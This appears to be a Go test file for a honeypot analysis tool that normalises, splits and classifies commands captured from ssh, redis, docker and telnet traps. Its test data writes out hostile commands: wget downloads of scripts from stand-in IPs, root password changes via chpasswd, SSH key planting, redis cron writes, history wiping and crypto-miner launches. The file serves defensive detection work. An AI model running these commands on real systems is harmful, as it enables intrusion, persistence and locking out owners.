package main

import (
	"strings"
	"testing"
)

func TestLabNorm(t *testing.T) {
	for _, c := range [][3]string{
		{"ip and digits", "wget http://198.51.100.7/a1.sh", "wget http://203.0.113.9:8080/a2.sh"},
		{"chpasswd", `echo "root:Abc123xy"|chpasswd|bash`, `echo "root:Zz9kkQ"|chpasswd|bash`},
		{"chpasswd without quotes", `echo root:Abc123xy | chpasswd`, `echo root:Zz9kkQ | chpasswd`},
		{"passwd", `echo -e "old1\nNew1\nNew1"|passwd|bash`, `echo -e "x\nQwe9\nQwe9"|passwd|bash`},
		{"temp name", `scp -qt "/dev/shm/QeYkZPlu"`, `scp -qt "/dev/shm/kFfBazIY"`},
		{"scp name", "scp -t /bin/q1yjsbuon2x3nik4", "scp -t /bin/lnyq5znxyj6aqyy7"},
		{"here-doc", "chpasswd <<'X'\nroot:Abc123xy\nX", "chpasswd <<'X'\nroot:Zz9kkQ\nX"},
	} {
		if labNorm(c[1]) != labNorm(c[2]) {
			t.Errorf("%s: %q != %q", c[0], labNorm(c[1]), labNorm(c[2]))
		}
		for _, pw := range []string{"Abc123xy", "New1"} {
			if strings.Contains(labNorm(c[1]), pw) {
				t.Errorf("%s: password in %q", c[0], labNorm(c[1]))
			}
		}
	}
	for _, c := range [][2]string{{"rm -rf /tmp/a", "rm -rf /etc/a"}, {"pkill secure.sh", "pkill auth.sh"}} {
		if labNorm(c[0]) == labNorm(c[1]) {
			t.Errorf("%q and %q must stay different", c[0], c[1])
		}
	}
}

func TestLabSim(t *testing.T) {
	a := labTokens("wget -q <IP>/a")
	if labSim(a, a) != 1 || labSim(a, labTokens("crontab -l")) != 0 || labSim(nil, nil) != 0 {
		t.Fatal("identical is 1, nothing in common is 0")
	}
}

func TestLabActs(t *testing.T) {
	for _, c := range []struct {
		trap, cmd string
		want      bool
	}{
		{"ssh", "wget http://198.51.100.7/a", true}, {"ssh", "crontab -l", true},
		{"ssh", "echo x >> .ssh/authorized_keys", true}, {"redis", "config dir /etc/cron.d", true},
		{"redis", "module LOAD /tmp/x.so", true}, {"docker", "docker create alpine (mounts /)", true},
		{"es", "ransom pay us", true}, {"ssh", "scp -t /bin/x", true}, {"telnet", "tftp -g -r a 198.51.100.7", true},
		{"ssh", "uname -a", false}, {"ssh", "curl ipinfo.io/org", false}, {"ssh", "cat /proc/cpuinfo", false},
		{"eth", "rpc rpc_modules", false}, {"docker", "docker create alpine\nsh -c sleep 5", false},
		{"es", "query GET /_search", false},
	} {
		if got := labActs(c.trap, labNorm(c.cmd)); got != c.want {
			t.Errorf("%s %q: %v", c.trap, c.cmd, got)
		}
	}
}

func TestLabSteps(t *testing.T) {
	for cmd, want := range map[string][]string{
		"cd /tmp; wget http://198.51.100.7/a && sh a": {"cd /tmp", "wget http://198.51.100.7/a", "sh a"},
		`echo "a;b"; id`:                       {`echo "a;b"`, "id"},
		`echo 'a&&b' || id`:                    {`echo 'a&&b'`, "id"},
		`echo a\;b; id`:                        {`echo a\;b`, "id"},
		"nohup x >/dev/null 2>&1 &":            {"nohup x >/dev/null 2>&1 &"},
		"case $A in x) a;; y) b;; esac":        {"case $A in x) a", "y) b; esac"},
		"for B in x y; do ./$B; done; rm -f x": {"for B in x y", "do ./$B; done", "rm -f x"},
		"done; id":                             {"done", "id"},
		"a\nb\r\n\nc":                          {"a", "b", "c"},
		`sh -c 'cd /tmp; ./a' >/dev/null`:      {"cd /tmp", "./a"},
		`it's broken; still one`:               {`it's broken; still one`},
	} {
		if got := labSteps(cmd); strings.Join(got, "¦") != strings.Join(want, "¦") {
			t.Errorf("%q: %q", cmd, got)
		}
	}
}

func TestLabRule(t *testing.T) {
	for step, want := range map[string]string{
		"uname -a": "recon", "grep -rn DB_PASSWORD /var/www": "creds", "wget http://198.51.100.7/a": "download",
		"sh a.sh": "run", "chroot /mnt/ /bin/sh": "escape", "config dir /etc/cron.d": "cron",
		`echo "ssh-rsa AAAA x" >> .ssh/authorized_keys`: "sshkey", `echo "root:x" | chpasswd`: "lockout",
		"unset HISTFILE": "history", "rm -rf /tmp/a": "delete", "mkdir -p /var/.c/.s": "hidden",
		"echo aGk= | base64 -d": "obfuscate", "./xmrig -o pool": "mine", "sleep 1": "other",
	} {
		if got := labRule(step); got != want {
			t.Errorf("%q: %s, want %s", step, got, want)
		}
	}
	seen, phase := map[string]bool{}, map[string]bool{}
	for _, x := range labTechs {
		if seen[x.ID] || x.Name == "" || (x.Mitre == "") != (x.ID == "other") {
			t.Errorf("bad technique %+v", x)
		}
		seen[x.ID], phase[x.Phase] = true, true
	}
	if len(seen) != 19 || len(phase) != 6 {
		t.Fatalf("%d techniques, %d phases", len(seen), len(phase))
	}
}
